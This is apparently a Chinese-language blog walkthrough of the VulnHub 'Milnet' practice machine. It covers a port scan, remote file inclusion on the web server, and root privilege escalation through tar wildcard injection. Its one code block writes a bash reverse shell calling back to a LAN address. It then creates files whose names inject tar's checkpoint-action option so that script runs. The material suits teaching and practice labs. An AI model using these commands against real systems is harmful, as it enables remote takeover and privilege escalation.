---
title: "VulnHub · Milnet"
published: 2024-10-11T13:43:00.000+00:00
description: "这台靶机的网络很棒，能桥接，还能自动告诉咋们IP地址 就两个端口，直接看80呗： 抓包看了一下数据包，发现确实存在远程文件包含： 弹shell吧，这里看报错就可以知道，应该是逻辑处理的地方添加了php后缀： 查了一些资料，关于tar通配符提"
category: "VulnHub"
tags: ["Linux"]
draft: false
lang: zh_CN
---
这台靶机的网络很棒，能桥接，还能自动告诉咋们IP地址

## 端口扫描

![](./img-01.webp)

![](./img-02.webp)

![](./img-03.webp)

## 渗透

就两个端口，直接看80呗：

![](./img-04.webp)

抓包看了一下数据包，发现确实存在远程文件包含：

![](./img-05.webp)

弹shell吧，这里看报错就可以知道，应该是逻辑处理的地方添加了php后缀：

![](./img-06.webp)

## 提权

![](./img-07.webp)

![](./img-08.webp)

查了一些资料，关于tar通配符提权：

[https://www.cnblogs.com/jhinjax/p/17067082.html](https://www.cnblogs.com/jhinjax/p/17067082.html)

第一次尝试失败了，我猜测是下面这个红框里面的原因，没有引号，中间有空格，让人操蛋的是，这玩意儿删不掉：

![](./img-09.webp)

重置了一下机器，然后这次我加上了引号就可以了

```
echo "bash -c 'bash -i >& /dev/tcp/192.168.5.66/8899 0>&1'">1.sh
touch "/var/www/html/--checkpoint-action=exec='sh 1.sh'"
touch "/var/www/html/--checkpoint=1"
```

![](./img-10.webp)

![](./img-11.webp)